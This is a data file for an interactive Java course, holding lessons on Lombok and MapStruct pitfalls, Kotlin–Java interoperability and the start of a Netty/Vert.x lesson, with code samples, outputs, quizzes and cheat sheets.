          'So configure `unmappedTargetPolicy = ReportingPolicy.ERROR`, best globally by the compiler argument `-Amapstruct.unmappedTargetPolicy=ERROR`. Now the build breaks and names the field; whoever really does not want it writes `ignore = true`, and that is a visible decision. This single setting is the strongest argument for MapStruct over writing by hand: there a forgotten line is not reported by anybody.'],
      c: ['key', 'Set ERROR globally: a forgotten field must not compile.'], on: ['javac'], bad: ['cls'], o: { mem: { l: 'BUILD', c: ['Unmapped target property:', '“deliveryDate”', 'BUILD FAILURE'], hl: [1] } }, note: 'warning → empty field in production;  error → 1 minute of work', m: ['how to notice?', 'ERROR', '200 warnings'] },
    { tag: 'CONCEPT', n: 'Updating', h: '@MappingTarget: PATCH into an existing entity',
      p: ['`void update(OrderPatch patch, @MappingTarget Order order)` writes into an existing object instead of making a new one. That is right for JPA: the entity is loaded, changed, and dirty checking saves it. With `nullValuePropertyMappingStrategy = IGNORE`, null in the patch means “leave unchanged”.',
          'The limits: “set to empty” can then no longer be expressed; for that you need JSON Merge Patch with a type that distinguishes “absent” from “null”. Never map `id` and `version` from the request into the entity, and no field such as `role` either: that would be mass assignment. A small request type with only the permitted fields solves both.'],
      c: ['warn', 'Null = “do not change” or “delete”? Decide it, and write a test.'], on: ['cls', 'jpa'], note: '@BeanMapping(nullValuePropertyMappingStrategy = IGNORE) void update(Patch p, @MappingTarget Order o)', m: ['how to patch?', '@MappingTarget', 'null is ambiguous'], hub: [['rest', 'validation']] },
    { tag: 'CASE', n: 'Both together', h: 'Case: “No property named customer exists”',
      p: ['A project uses Lombok and MapStruct. After an update of the build file MapStruct reports that `Order` has no properties. It does have `@Getter`. The reason: MapStruct ran **before** Lombok and saw a class without getters. The remedy is the small artefact `lombok-mapstruct-binding`: with it MapStruct waits until Lombok has finished.',
          'And since **JDK 23**, `javac` no longer runs processors that merely lie on the classpath. They have to be listed under `annotationProcessorPaths` (Maven) or `annotationProcessor` (Gradle), or be enabled with `-proc:full`. Symptom otherwise: “cannot find symbol getX()” everywhere after a JDK update. The third code tab shows a complete configuration.'],
      c: ['tip', 'Processor path: lombok, lombok-mapstruct-binding, mapstruct-processor.'], on: ['javac'], v: 'JDK 23+', o: { mem: { l: 'PROCESSOR PATH', c: ['lombok', 'lombok-mapstruct-binding', 'mapstruct-processor'], hl: [1] } }, note: 'cannot find symbol getCustomer() → processors are not running', m: ['what is missing?', 'binding, path', 'JDK update without preparation'] },
    { tag: 'RECAP', n: 'Summary', h: 'Rules for daily work',
      p: ['In the interview you are often asked: “Do you use Lombok? What are the drawbacks?” A good answer names both: less routine code, but a dependence on compiler internals, hidden methods and dangerous defaults such as `@Data`. Then your rule: records for data, few annotations for the rest, never `@Data` on entities.',
          'With MapStruct the question is “why not by hand?”. For three fields by hand is perfectly fine. With thirty fields and twenty types the checked variant wins, because it reports the forgotten field.'],
      table: [['Situation', 'Do'], ['DTO, value', 'record'], ['service', '@RequiredArgsConstructor, @Slf4j'], ['entity', '@Getter; equals by hand; no @Data'], ['builder', '@Builder.Default, @NonNull'], ['mapping', 'MapStruct with ERROR'], ['3 fields', 'by hand / static from()'], ['JDK update', 'Lombok first, processor path']],
      c: ['key', 'Generated code is your code: know what is in it.'], on: ['src', 'javac', 'cls', 'jpa'], note: 'javap -p Order.class → look for yourself', m: ['short form?', 'record, few annotations, ERROR', '@Data everywhere'] },
  ],
  code: { title: 'JAVA', name: 'LombokTraps.java', lib: 'Lombok', src: `import java.util.*;
import lombok.*;

public class LombokTraps {
    @Data @AllArgsConstructor static class Tag { private String name; }

    @Value @Builder(toBuilder = true) static class Order {
        @NonNull String customer;
        @Singular List<String> items;
        @Builder.Default int priority = 3;
    }

    @Data static class Parent { private long id; }
    @Data @EqualsAndHashCode(callSuper = false) static class Child extends Parent { private String name = "x"; }

    @Data static class Author { private String name = "Ana"; private List<Book> books = new ArrayList<>(); }
    @Data static class Book { private Author author; }

    @RequiredArgsConstructor static class Service { @Getter private final String repo; private int counter; }

    public static void main(String[] args) {
        Tag tag = new Tag("old");
        Set<Tag> set = new HashSet<>(Set.of(tag));
        tag.setName("new");
        System.out.println(tag + ", contains: " + set.contains(tag) + ", size: " + set.size());

        Order order = Order.builder().customer("Ana").item("Pen").item("Book").build();
        System.out.println(order);
        System.out.println(order.toBuilder().priority(1).build().getPriority() + " " + order.getPriority());
        try { Order.builder().item("Pen").build(); } catch (NullPointerException e) { System.out.println(e.getMessage()); }
        try { order.getItems().add("Cup"); } catch (UnsupportedOperationException e) { System.out.println("items cannot be changed"); }

        Child a = new Child(), b = new Child();
        a.setId(1); b.setId(2);
        System.out.println("ids 1 and 2, equal? " + a.equals(b));

        Author author = new Author();
        Book book = new Book(); book.setAuthor(author); author.getBooks().add(book);
        try { author.toString(); } catch (StackOverflowError e) { System.out.println("toString: StackOverflowError"); }

        System.out.println(new Service("orders").getRepo());
    }
}`, out: `LombokTraps.Tag(name=new), contains: false, size: 1
LombokTraps.Order(customer=Ana, items=[Pen, Book], priority=3)
1 3
customer is marked non-null but is null
items cannot be changed
ids 1 and 2, equal? true
toString: StackOverflowError
orders` },
  codes: [
    { title: 'JAVA', name: 'OrderMapping.java', lib: 'MapStruct + Lombok', src: `import java.math.BigDecimal;
import java.time.LocalDate;
import java.util.*;
import lombok.*;
import org.mapstruct.*;
import org.mapstruct.factory.Mappers;

public class OrderMapping {
    @Getter @Setter @AllArgsConstructor @NoArgsConstructor
    public static class Customer { private String name; private String city; }

    @Getter @Setter @NoArgsConstructor
    public static class Order {
        private long id; private Customer customer; private BigDecimal total; private LocalDate shippingDate; private List<Integer> itemIds;
    }

    public record OrderDto(long id, String customerName, String total, LocalDate deliveryDate, List<String> itemIds, String currency) { }
    public record OrderPatch(BigDecimal total, LocalDate shippingDate) { }

    @Mapper(unmappedTargetPolicy = ReportingPolicy.ERROR)
    public interface OrderMapper {
        @Mapping(source = "customer.name", target = "customerName", defaultValue = "unknown")
        @Mapping(source = "shippingDate", target = "deliveryDate")
        @Mapping(target = "currency", constant = "EUR")
        OrderDto toDto(Order order);

        List<OrderDto> toDtos(List<Order> orders);

        @Mapping(target = "id", ignore = true) @Mapping(target = "customer", ignore = true) @Mapping(target = "itemIds", ignore = true)
        @BeanMapping(nullValuePropertyMappingStrategy = NullValuePropertyMappingStrategy.IGNORE)
        void update(OrderPatch patch, @MappingTarget Order order);

        default String money(BigDecimal amount) { return amount == null ? "-" : amount.setScale(2).toPlainString(); }
    }

    public static void main(String[] args) {
        OrderMapper mapper = Mappers.getMapper(OrderMapper.class);
        System.out.println(mapper.getClass().getSimpleName());

        Order order = new Order();
        order.setId(7); order.setCustomer(new Customer("Ana", "Graz")); order.setTotal(new BigDecimal("24.5"));
        order.setShippingDate(LocalDate.of(2026, 12, 28)); order.setItemIds(List.of(1, 2));
        System.out.println(mapper.toDto(order));

        mapper.update(new OrderPatch(new BigDecimal("20"), null), order);
        System.out.println(order.getTotal() + " " + order.getShippingDate());

        System.out.println(mapper.toDtos(List.of(new Order())).getFirst());
    }
}`, out: `OrderMapping$OrderMapperImpl
OrderDto[id=7, customerName=Ana, total=24.50, deliveryDate=2026-12-28, itemIds=[1, 2], currency=EUR]
20 2026-12-28
OrderDto[id=0, customerName=unknown, total=-, deliveryDate=null, itemIds=null, currency=EUR]`, note: 'The build only works because Lombok finishes its getters before MapStruct looks.' },
    { title: 'XML', name: 'pom.xml', src: `<plugin>
  <artifactId>maven-compiler-plugin</artifactId>
  <configuration>
    <annotationProcessorPaths>
      <path><groupId>org.projectlombok</groupId><artifactId>lombok</artifactId><version>\${lombok.version}</version></path>
      <path><groupId>org.projectlombok</groupId><artifactId>lombok-mapstruct-binding</artifactId><version>0.2.0</version></path>
      <path><groupId>org.mapstruct</groupId><artifactId>mapstruct-processor</artifactId><version>\${mapstruct.version}</version></path>
    </annotationProcessorPaths>
    <compilerArgs>
      <arg>-Amapstruct.unmappedTargetPolicy=ERROR</arg>
      <arg>-Amapstruct.defaultComponentModel=spring</arg>   <!-- mappers become Spring beans -->
    </compilerArgs>
  </configuration>
</plugin>

<!-- lombok.config, in the root directory:
config.stopBubbling = true
lombok.addLombokGeneratedAnnotation = true
lombok.sneakyThrows.flagUsage = error
lombok.data.flagUsage = warning
-->` },
  ],
  quiz: [
    ['Why does @Data not belong on JPA entities?', ['It is slower', 'toString, equals and hashCode follow relations and mutable fields', 'JPA forbids getters', 'It needs a licence'], 1, 'Cycles, lazy loading, and a changing hash code.'],
    ['How do you ensure that MapStruct reports a forgotten target field?', ['With a test for each field', 'It always throws an exception', 'unmappedTargetPolicy = ERROR', 'By @NonNull'], 2, 'By default it is only a warning.'],
    ['After an update to JDK 23+ every getter generated by Lombok is missing. The usual cause?', ['Processors are no longer found implicitly on the classpath', 'Getters were removed', 'Records replace them', 'The heap is too small'], 0, 'List them in annotationProcessorPaths.'],
  ],
  cheat: ['Lombok edits the class through compiler internals: check its version at each JDK update.', 'Good: @Getter, @RequiredArgsConstructor, @Slf4j, @Builder (+ @Builder.Default, @NonNull).', 'Careful: @Data (mutable hash), @EqualsAndHashCode with inheritance, @SneakyThrows.', 'Entities: no @Data; equals/hashCode by id; toString without relations.', 'Data → record.', 'MapStruct: interface → generated assignments; ERROR for unmapped fields.', '@MappingTarget + IGNORE for PATCH; never map id, version, role from a request.', 'Processor path: lombok, lombok-mapstruct-binding, mapstruct-processor (JDK 23+).'],
}),
'kotlin-interop': lesson({
  min: 23,
  learn: ['Read Kotlin as a Java developer', 'Explain what null safety does and where it ends', 'Say what a Kotlin class looks like seen from Java', 'Call Kotlin from Java and the other way round', 'Use Kotlin with Spring without stepping into the usual traps', 'Judge whether mixing or moving makes sense'],
  met: ['Topic', 'Kotlin', 'Seen from Java'],
  boxes: [['java', 'Java code', 'code', '.java'], ['kotlin', 'Kotlin code', 'sparkle', '.kt'], ['byte', 'Same bytecode', 'chip', '.class'], ['spring', 'Spring & JPA', 'gear', 'plugins: open, no-arg']],
  extra: { mem: { k: 'chips', x: 500, y: 330, w: 860, l: 'WHAT JAVA SEES', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'Why Kotlin?', h: 'A second language on the same machine',
      p: ['**Kotlin** comes from JetBrains, compiles to ordinary bytecode, and runs on the same JVM with the same libraries. It has been Google’s preferred language for Android since 2019, and it is found in many Spring backends. In job adverts you often read “Java or Kotlin”.',
          'You do not have to become a Kotlin specialist. But you should be able to read a Kotlin file, know how both languages call each other, and where the borders lie. The good news: you know 80 % already, because collections, threads, Spring and the garbage collector are the same.'],
      c: ['key', 'Other syntax, same bytecode, same libraries.'], on: ['java', 'kotlin', 'byte'], note: '.java + .kt → .class → one JAR', m: ['what is it?', 'JVM language', 'a new platform'] },
    { tag: 'CONCEPT', n: 'Reading', h: 'Reading Kotlin in five minutes',
      p: ['`fun` declares a function, the type comes after the name: `fun total(items: List<Item>): Int`. `val` cannot be reassigned, `var` can. There are no semicolons, no `new`, and `if` and `when` return values. Strings contain expressions: `"Hello $name"`. Functions may stand outside of classes and have default values and named arguments.',
          'If a lambda is the last argument, it is written behind the parentheses, and its only parameter is called `it`: `items.filter { it.price > 10 }.sumOf { it.price }`. That is a normal call of a function, not special syntax. With these two rules you can read most Kotlin code, including Gradle build files with `.kts`.'],
      table: [['Java', 'Kotlin'], ['final var x = 1;', 'val x = 1'], ['new Order("7")', 'Order("7")'], ['x instanceof Card c', 'x is Card (then x is a Card)'], ['switch expression', 'when (x) { … }'], ['a == null ? b : a', 'a ?: b'], ['a.equals(b)', 'a == b'], ['a == b (reference)', 'a === b'], ['stream().map(f).toList()', 'map { f(it) }']],
      c: ['warn', '== calls equals in Kotlin. Reference comparison is ===.'], on: ['kotlin'], note: 'items.filter { it.price > 10 }.sumOf { it.price }', m: ['how to read?', 'name: type, it, {…}', '== means equals'] },
    { tag: 'CONCEPT', n: 'Null safety', h: 'The type says whether null is allowed',
      p: ['`String` can never be null, `String?` can. The compiler refuses `name.length` on a `String?`, until you have checked, or write `name?.length` (null remains null) or `name ?: "guest"` (substitute value). With `!!` you claim that it is not null, and get an exception if you were wrong.',
          'That moves most NullPointerExceptions into the compilation. In Java the same aim is followed with `Optional` for return values and with annotations: Spring 7 uses **JSpecify** (`@Nullable`, `@NullMarked`), which tools and the Kotlin compiler evaluate.'],
      c: ['key', 'String ≠ String?: absence is part of the type.'], on: ['kotlin'], o: { mem: { l: 'TYPES', c: ['String → never null', 'String? → check first', 'String! → from Java, unknown'], hl: [2] } }, note: 'name?.length ?: 0', m: ['null?', 'part of the type', '!! everywhere'] },
    { tag: 'PROBLEM', n: 'Platform types', h: 'Where null safety ends: at the border to Java',
      p: ['A Java method `String getCity()` says nothing about null. Kotlin shows such a type as `String!`, a **platform type**: you may treat it as either. If you write `val city: String = customer.city` and Java returns null, there is a NullPointerException right at this line.',
          'In the other direction, Kotlin protects itself: each public function checks its non-null parameters at the entrance. Call it from Java with null, and you get “Parameter specified as non-null is null: method …, parameter s”. So the border is where the errors arise. Annotate your Java interfaces with JSpecify, or assign the result to a `String?` in Kotlin at once.'],
      c: ['warn', 'Values from Java, from JSON and from the database: do not trust, declare as nullable.'], on: ['kotlin', 'byte'], bad: ['java'], o: { mem: { l: 'BORDER', c: ['Java: getCity() → null', 'Kotlin: val c: String', '→ NPE'], hl: [2] } }, note: 'Parameter specified as non-null is null: method shop.Texts.lenOf, parameter s', m: ['always safe?', 'not at the border', 'String! overlooked'] },
    { tag: 'CONCEPT', n: 'data class', h: 'data class: the older sibling of the record',
      p: ['`data class Order(val id: String, val total: Int = 0)` generates constructor, `equals`, `hashCode`, `toString` and `copy`. `order.copy(total = 5)` makes a changed copy; Java records still lack that. `val (id, total) = order` takes it apart.',
          'From Java it looks like this: `getId()`, `getTotal()`, `component1()`, and `copy(…)` with **all** arguments. Default values do not exist for Java: only the full constructor is visible, unless `@JvmOverloads` generates the shorter ones. If a `data class` is to be a real record, there is `@JvmRecord`. And as with `@Data`: as a JPA entity it is unsuitable, for the same reasons.'],
      c: ['tip', 'Default values are invisible to Java without @JvmOverloads.'], on: ['kotlin', 'byte'], o: { mem: { l: 'JAVA SEES', c: ['Order(String, int, String)', 'getId()', 'component1()', 'copy(String, int, String)'], hl: [3] } }, note: 'order.copy(total = 5)   ↔   order.copy("7", 5, null)', m: ['like a record?', 'yes, plus copy', 'as an entity'] },
    { tag: 'CONCEPT', n: 'Extension functions', h: 'Extension functions: a static method in disguise',
      p: ['`fun String.shout() = uppercase() + "!"` seems to add a method to `String`. In truth a **static** method with the receiver as its first parameter is created. In Java you call `TextsKt.shout("hi")`: the file `Texts.kt` becomes the class `TextsKt`, or another name with `@file:JvmName("Texts")`.',
          'This explains two things. Extensions have no access to private fields. And they are bound **statically**: the declared type decides, not the object, so there is no polymorphism. If the class has a method of the same name, that one always wins. The first tab shows both in plain Java. The whole Kotlin library for collections, such as `filter` and `map` on `List`, consists of such functions.'],
      c: ['key', 'Extension = static method, first parameter = receiver.'], on: ['kotlin', 'byte', 'java'], o: { mem: { l: 'BYTECODE', c: ['static String shout(String $this$shout)', 'TextsKt.shout("hi")'], hl: [0] } }, note: '"hi".shout()   →   TextsKt.shout("hi")', m: ['a new method?', 'static, by declared type', 'polymorphism'] },
    { tag: 'CONCEPT', n: 'object, companion', h: 'No static: object and companion object',
      p: ['Kotlin has no `static`. `object Config` is a singleton; in Java: `Config.INSTANCE.zone()`. What belongs to a class but not to an instance stands in the `companion object`; in Java: `Repo.Companion.open()`. With `@JvmStatic` a real static method is added, with `const val` or `@JvmField` a field without a getter.',
          'Other names change too. `val isOpen` stays `isOpen()`, `var note` becomes `getNote()`/`setNote()`. Functions with an `@JvmInline value class` as parameter get a suffix such as `send-sOOWC3g` and cannot be called from Java. If a Kotlin library is meant for Java users as well, write a test **in Java**: it shows at once how the interface feels.'],
      table: [['Kotlin', 'From Java'], ['object Config { fun zone() }', 'Config.INSTANCE.zone()'], ['… @JvmStatic fun region()', 'Config.region()'], ['companion object { fun open() }', 'Repo.Companion.open()'], ['const val MAX = 10', 'Config.MAX'], ['val name', 'getName()'], ['fun f() in Texts.kt', 'TextsKt.f()']],
      c: ['tip', 'Library for both languages? One test written in Java.'], on: ['byte', 'java'], note: '@JvmStatic, @JvmField, @JvmOverloads, @JvmName, @Throws', m: ['where is static?', 'INSTANCE, Companion', 'mangled names'] },
    { tag: 'PROBLEM', n: 'Exceptions', h: 'Kotlin has no checked exceptions',
      p: ['In Kotlin, no exception must be caught or declared. If a Kotlin function throws an `IOException`, its signature shows nothing of it. In Java you cannot even catch it specifically: `catch (IOException e)` does not compile, because the compiler believes that it can never happen. `@Throws(IOException::class)` adds the declaration.',
          'In Spring there is a second effect: `@Transactional` rolls back on `RuntimeException` and `Error`, not on checked ones. In Kotlin a checked exception from a Java library passes through unnoticed, and the transaction is **committed**. Set `rollbackFor = Exception::class`, or globally with `@EnableTransactionManagement(rollbackOn = ALL_EXCEPTIONS)`.'],
      c: ['warn', 'Kotlin + @Transactional: checked exceptions do not roll back.'], on: ['kotlin', 'spring'], bad: ['java'], note: '@Throws(IOException::class) fun load(): String', m: ['which exceptions?', 'all unchecked', 'commit in spite of an error'] },
    { tag: 'CONCEPT', n: 'Kotlin and Spring', h: 'Spring needs two compiler plug-ins',
      p: ['Classes and methods are **final** by default in Kotlin. Spring’s CGLIB proxies must inherit, though: `@Transactional` and `@Configuration` would fail or do nothing. The plug-in `kotlin-spring` opens classes with these annotations automatically. For JPA, `kotlin-jpa` generates the empty constructor, and entities should be opened too, for lazy loading.',
          'The Spring Initializr sets this up; in old projects it has to be checked. Jackson needs the Kotlin module, so that default values and non-null types are respected. For Bean Validation: `@NotBlank val name: String` puts the annotation on the constructor parameter or property, depending on the version; `@field:NotBlank` is unambiguous. Validation that silently does not work is a classic.'],
      c: ['key', 'kotlin-spring (open), kotlin-jpa (no-arg), the Jackson module, @field: for validation.'], on: ['spring', 'kotlin'], o: { mem: { l: 'PLUG-INS', c: ['kotlin-spring → open', 'kotlin-jpa → no-arg', 'jackson-module-kotlin'], hl: [0, 1] } }, note: 'data class NewOrder(@field:NotBlank val customer: String)', m: ['what is needed?', '2 plug-ins + module', 'final classes without proxies'] },
    { tag: 'THEORY', n: 'Coroutines', h: 'Coroutines and virtual threads',
      p: ['A `suspend fun` can pause without holding a thread. The compiler rebuilds it as a state machine and adds a parameter of type `Continuation`; that is why Java cannot call it comfortably. Coroutines run in a **scope**: if the scope ends, all children end. This idea is called *structured concurrency*, and Java pursues it with `StructuredTaskScope`.',
          '**Virtual threads** solve the same problem without changing signatures: blocking code stays blocking code and is still cheap. For classic request handling on the server with Spring MVC they are the simpler way, for Kotlin too. Coroutines remain strong for Android, for streams with `Flow`, and where cancellation and limits shall be precisely controlled. What does not go together: calling blocking JDBC in a coroutine without `Dispatchers.IO`.'],
      c: ['tip', 'On the server: virtual threads for blocking code, coroutines for Flow and Android.'], on: ['kotlin'], v: 'Java 21+', o: { mem: { l: 'SIGNATURE', c: ['suspend fun find(id): Order?', '→ Object find(String, Continuation)'], hl: [1] } }, note: 'coroutineScope { val a = async { … }; val b = async { … }; a.await() + b.await() }', m: ['against threads?', 'suspend = state machine', 'JDBC in a coroutine'] },
    { tag: 'CONCEPT', n: 'Mixing', h: 'Both in one project: how the build works',
      p: ['Java and Kotlin may be in the same module and use each other. The Kotlin compiler runs **first** and reads the Java sources as well; then `javac` compiles with the Kotlin classes on its path. In Maven the order of the plug-ins must be right, Gradle does it itself.',
          'One gap: code that **Lombok** generates in Java classes is not visible to the Kotlin compiler, as it looks before Lombok has worked. There is an experimental plug-in; more robust is to turn the affected classes into records first. Annotation processors for Kotlin run through **KSP** or the older kapt. Also set `jvmTarget` to the same value for both, or the build stops.'],
      c: ['warn', 'Mixed module + Lombok: Kotlin does not see the getters.'], on: ['java', 'kotlin', 'byte'], bad: ['spring'], o: { mem: { l: 'BUILD', c: ['1 kotlinc (reads .java)', '2 javac (reads Kotlin .class)', '3 one JAR'], hl: [0] } }, note: 'src/main/kotlin + src/main/java', m: ['mix?', 'kotlinc first', 'Lombok invisible'] },
    { tag: 'TRADE-OFF', n: 'Java or Kotlin', h: 'What Java has meanwhile caught up with',
      p: ['Many arguments of 2017 no longer hold: Java has `var`, records, sealed types, `switch` with patterns, text blocks and virtual threads. What Kotlin still has: null in the type system, default and named arguments, extension functions, `copy`, scope functions, no checked exceptions, and DSLs such as Gradle’s.',
          'Against it: one more compiler, longer builds, a smaller labour market, and the temptation of clever one-liners (`let`, `also`, `run`, `apply` nested). For a team with Kotlin experience it is a very good language for the backend. For a Java team without pressure the gain is smaller than it was, and the change costs months of attention.'],
      table: [['', 'Java 25', 'Kotlin 2'], ['null', 'annotations (JSpecify)', 'in the type'], ['data', 'record', 'data class + copy'], ['closed hierarchies', 'sealed + switch', 'sealed + when'], ['concurrency', 'virtual threads', 'coroutines (and virtual threads)'], ['default arguments', 'overloads, builder', 'yes'], ['build', 'fast', 'slower']],
      c: ['key', 'Kotlin still leads in null safety and brevity; the gap is smaller than in 2017.'], on: ['java', 'kotlin'], note: 'who maintains the code in 5 years?', m: ['which one?', 'the team decides', 'out of fashion'] },
    { tag: 'CASE', n: 'Migration', h: 'Case: moving in small steps instead of a rewrite',
      p: ['A team wants to go to Kotlin. It starts with the **tests**: no risk for production, everyone learns. After two months new classes are written in Kotlin, and old ones are converted when they are changed anyway. IntelliJ translates a Java file with one shortcut; the result compiles but looks like Java: `!!` everywhere, `var` instead of `val`. So every conversion is revised and is a commit of its own, first the renaming, then the change, so that the history in Git remains.',
          'What helped: one module at a time, rules by ktlint and detekt, and a decision about what stays. The old billing module with 40,000 lines of Java stayed Java; it works and rarely changes. That is not a failure. Because both work together, there is no need for an end date.'],
      c: ['tip', 'Tests first, new code next, old code only when it is touched.'], on: ['java', 'kotlin', 'byte'], note: 'commit 1: rename .java → .kt     commit 2: convert     commit 3: tidy up', m: ['how to begin?', 'tests, then new', 'rewrite everything'] },
    { tag: 'RECAP', n: 'Summary', h: 'What a Java developer should know about Kotlin',
      p: ['If you are asked in an interview: “We use Kotlin, is that a problem?”, you can say: “I can read it and know how it works together with Java. In the first weeks I would write Kotlin that looks like Java, and learn the idioms in reviews.” That is honest and usually enough.',
          'Know the three borders: null from Java (platform types), exceptions without declaration, and final classes with Spring. These are the errors that occur in mixed projects again and again.'],
      table: [['Topic', 'Sentence'], ['null', 'String? must be checked; String! comes from Java'], ['==', 'means equals'], ['data class', 'record + copy; not for entities'], ['extension', 'static method, declared type decides'], ['object', 'INSTANCE, Companion, @JvmStatic'], ['exceptions', 'all unchecked; @Throws, rollbackFor'], ['Spring', 'kotlin-spring, kotlin-jpa, @field:'], ['suspend', 'Continuation parameter; virtual threads as the alternative']],
      c: ['key', 'The three borders: null, exceptions, final.'], on: ['java', 'kotlin', 'byte', 'spring'], note: 'javap shows what Java sees', m: ['short form?', 'null, exceptions, final', 'only syntax'] },
  ],
  code: { title: 'JAVA', name: 'KotlinSeenFromJava.java', src: `import java.util.*;

/** What the Kotlin compiler makes of a few lines, written out as Java. */
public class KotlinSeenFromJava {

    // data class Order(val id: String, val total: Int = 0) { }
    static final class Order {
        private final String id; private final int total;
        Order(String id, int total) {
            this.id = Objects.requireNonNull(id, "Parameter specified as non-null is null: parameter id");
            this.total = total;
        }
        String getId() { return id; }
        int getTotal() { return total; }
        String component1() { return id; }
        int component2() { return total; }
        Order copy(String id, int total) { return new Order(id, total); }
        // for Kotlin callers: bit 1 set = id was not given, bit 2 set = total was not given
        static Order copyDefault(Order o, String id, int total, int mask) {
            return o.copy((mask & 1) != 0 ? o.id : id, (mask & 2) != 0 ? o.total : total);
        }
        @Override public String toString() { return "Order(id=" + id + ", total=" + total + ")"; }
    }

    static class Animal { String name() { return "animal"; } }
    static class Dog extends Animal { @Override String name() { return "dog"; } }

    // fun Animal.sound() = "?"      fun Dog.sound() = "wuff"
    static String sound(Animal receiver) { return "?"; }
    static String sound(Dog receiver) { return "wuff"; }

    // object Config { fun zone() = "a"; @JvmStatic fun region() = "eu" }
    static final class Config {
        static final Config INSTANCE = new Config();
        private Config() { }
        String zone() { return "a"; }
        static String region() { return "eu"; }
    }

    public static void main(String[] args) {
        Order order = new Order("7", 5);
        System.out.println(order + " → " + Order.copyDefault(order, null, 9, 1));   // order.copy(total = 9)

        Animal pet = new Dog();
        System.out.println("method: " + pet.name() + ", extension: " + sound(pet)); // declared type decides

        System.out.println(Config.INSTANCE.zone() + " " + Config.region());

        String city = null;                                                        // city?.length ?: 0
        System.out.println(city != null ? city.length() : 0);
        try { new Order(null, 1); } catch (NullPointerException e) { System.out.println(e.getMessage()); }

        String a = "abc", b = new String("abc");                                   // Kotlin: a == b, a === b
        System.out.println(Objects.equals(a, b) + " " + (a == b));
    }
}`, out: `Order(id=7, total=5) → Order(id=7, total=9)
method: dog, extension: ?
a eu
0
Parameter specified as non-null is null: parameter id
true false` },
  codes: [
    { title: 'KOTLIN', name: 'Texts.kt', src: `@file:JvmName("Texts")
package shop
import java.io.IOException

data class Order @JvmOverloads constructor(val id: String, val total: Int = 0, var note: String? = null)

fun String.shout(times: Int = 1): String = uppercase() + "!".repeat(times)
fun lenOf(s: String) = s.length

object Config {
    @JvmStatic fun region() = "eu"
    fun zone() = "a"
    const val MAX = 10
}

class Repo {
    companion object { @JvmStatic fun open() = Repo(); fun other() = 1 }
    @Throws(IOException::class) fun load(): String = throw IOException("x")
    fun loadQuiet(): String = throw IOException("y")
    suspend fun find(id: String): Order? = null
    val isOpen = true
}

sealed interface Pay {
    data class Card(val number: String) : Pay
    data object Cash : Pay
}
fun describe(p: Pay) = when (p) { is Pay.Card -> "card " + p.number; Pay.Cash -> "cash" }   // no else needed` },
    { title: 'JAVA', name: 'UseIt.java (calls Texts.kt)', norun: true, src: `import shop.*;

public class UseIt {
    public static void main(String[] args) {
        Order o = new Order("7", 5);                        // exists thanks to @JvmOverloads
        System.out.println(o + " " + o.getId() + " " + o.copy("8", 1, null));   // copy: always all arguments

        System.out.println(Texts.shout("hi", 2));           // extension: static, "times" must be given
        System.out.println(Config.region() + Config.INSTANCE.zone() + Config.MAX + Repo.Companion.other());

        try { new Repo().loadQuiet(); }                     // catch (IOException e) would not compile here
        catch (Exception e) { System.out.println(e.getClass()); }

        try { Texts.lenOf(null); }
        catch (NullPointerException e) { System.out.println(e.getMessage()); }

        System.out.println(Texts.describe(Pay.Cash.INSTANCE));
    }
}
/* Output (Kotlin 2.5.0):
Order(id=7, total=5, note=null) 7 Order(id=8, total=1, note=null)
HI!!
eua101
class java.io.IOException
Parameter specified as non-null is null: method shop.Texts.lenOf, parameter s
cash
*/` },
    { title: 'JAVA', name: 'KotlinLibrary.java', lib: 'Kotlin standard library', src: `import java.util.*;
import kotlin.*;
import kotlin.collections.CollectionsKt;
import kotlin.jvm.functions.Function1;
import kotlin.text.StringsKt;

public class KotlinLibrary {
    public static void main(String[] args) {
        // "extension functions" of Kotlin are static methods in classes ending with Kt
        List<Integer> numbers = List.of(5, 3, 8, 1);
        System.out.println(CollectionsKt.chunked(numbers, 3));
        System.out.println(CollectionsKt.map(numbers, n -> n * 2));
        System.out.println(StringsKt.padStart("7", 3, '0'));

        Function1<String, Integer> length = String::length;      // the type (String) -> Int
        System.out.println(length.invoke("Kotlin"));

        Pair<String, Integer> pair = TuplesKt.to("a", 1);        // "a" to 1
        System.out.println(pair + " " + pair.component2());

        CollectionsKt.forEach(List.of("x", "y"), s -> { System.out.print(s + " "); return Unit.INSTANCE; });
        System.out.println();

        Lazy<String> lazy = LazyKt.lazy(() -> { System.out.print("(computed) "); return "value"; });
        System.out.println(lazy.getValue() + " " + lazy.getValue());
    }
}`, out: `[[5, 3, 8], [1]]
[10, 6, 16, 2]
007
6
(a, 1) 1
x y 
(computed) value value`, note: 'A void lambda for Kotlin has to return Unit.INSTANCE.' },
  ],
  quiz: [
    ['What does == do in Kotlin?', ['Compares references', 'Calls equals (null-safe)', 'Is forbidden', 'Compares hash codes'], 1, 'References are compared by ===.'],
    ['What is an extension function in bytecode?', ['A subclass', 'A changed String class', 'A static method with the receiver as its first parameter', 'A proxy'], 2, 'Hence it is bound to the declared type.'],
    ['Why does Spring need the kotlin-spring plug-in?', ['Kotlin classes are final, proxies must inherit', 'Kotlin has no annotations', 'For faster builds', 'For coroutines'], 0, 'The plug-in opens the annotated classes.'],
  ],
  cheat: ['val/var, fun name(p: Type): Type, it, a ?: b, a?.b, when.', '== is equals, === is identity.', 'String never null, String? check, String! from Java: careful.', 'data class = record + copy; default values need @JvmOverloads for Java.', 'File Texts.kt → class TextsKt; object → INSTANCE; companion → Companion.', 'No checked exceptions: @Throws for Java, rollbackFor for @Transactional.', 'Spring: kotlin-spring, kotlin-jpa, Jackson module, @field:NotBlank.', 'Move: tests, new code, then what is touched; Lombok is invisible to Kotlin.'],
}),
'netty-vertx': lesson({
  min: 25,
  learn: ['Explain how one thread serves ten thousand connections', 'Read a Netty pipeline and say what each handler does', 'Cut a TCP byte stream into messages correctly', 'Know why ByteBufs are counted, and how leaks arise', 'Write a small Vert.x application with an event bus', 'Decide between an event loop and virtual threads'],
  met: ['Topic', 'Rule', 'Trap'],
  boxes: [['conns', 'Connections', 'globe', 'thousands, mostly idle'], ['loop', 'Event loop', 'clock', '1 thread, never waits'], ['pipe', 'Pipeline', 'filter', 'bytes → message → logic'], ['worker', 'Worker threads', 'gear', 'for blocking work']],
  extra: { mem: { k: 'chips', x: 500, y: 330, w: 860, l: 'WHAT IS HAPPENING', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'Under the surface', h: 'You use Netty every day without seeing it',
